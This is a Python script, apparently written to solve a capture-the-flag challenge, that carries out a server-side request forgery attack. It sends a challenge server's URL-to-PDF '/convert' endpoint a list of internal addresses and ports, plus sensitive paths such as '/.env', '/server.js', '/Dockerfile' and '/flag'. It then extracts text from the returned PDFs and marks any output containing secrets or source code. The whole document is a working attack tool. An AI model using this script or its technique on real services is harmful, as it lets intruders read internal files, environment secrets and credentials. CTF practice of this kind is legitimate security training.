import requests, subprocess, os, re, sys

BASE = "http://txg.chal2.teagod.tech:8722"
hosts = ["127.0.0.1", "localhost", "0.0.0.0"]
ports = [8722, 3000, 5000, 8000, 8080]

paths = [
    "/", "/main.js", "/style.css",
    "/package.json", "/package-lock.json",
    "/server.js", "/app.js", "/index.js",
    "/src/server.js", "/src/app.js", "/src/index.js",
    "/routes/index.js", "/controllers/index.js",
    "/Dockerfile", "/.env", "/flag", "/flag.txt",
]

def pdf_to_text(path):
    try:
        out = subprocess.check_output(["pdftotext", path, "-"], stderr=subprocess.DEVNULL, timeout=5)
        return out.decode("utf-8", "ignore")
    except Exception as e:
        return ""

def conv(url, name):
    print(f"\n[*] {url}")
    try:
        r = requests.post(BASE + "/convert", data={"url": url}, timeout=20)
    except Exception as e:
        print("ERR", e)
        return

    print("status =", r.status_code, "ctype =", r.headers.get("content-type"), "len =", len(r.content))
    print("head =", r.content[:40])

    safe = re.sub(r"[^a-zA-Z0-9_.-]+", "_", name)
    raw = f"out_{safe}.bin"
    open(raw, "wb").write(r.content)

    if r.content.startswith(b"%PDF"):
        pdf = raw + ".pdf"
        os.rename(raw, pdf)
        txt = pdf_to_text(pdf)
        print("---- text preview ----")
        print(txt[:2000])
        if any(x in txt.lower() for x in ["flag", "teag", "ctf{", "require(", "express", "process.env"]):
            print("[!!!] interesting:", pdf)

for h in hosts:
    for p in ports:
        for path in paths:
            conv(f"http://{h}:{p}{path}", f"{h}_{p}_{path}")
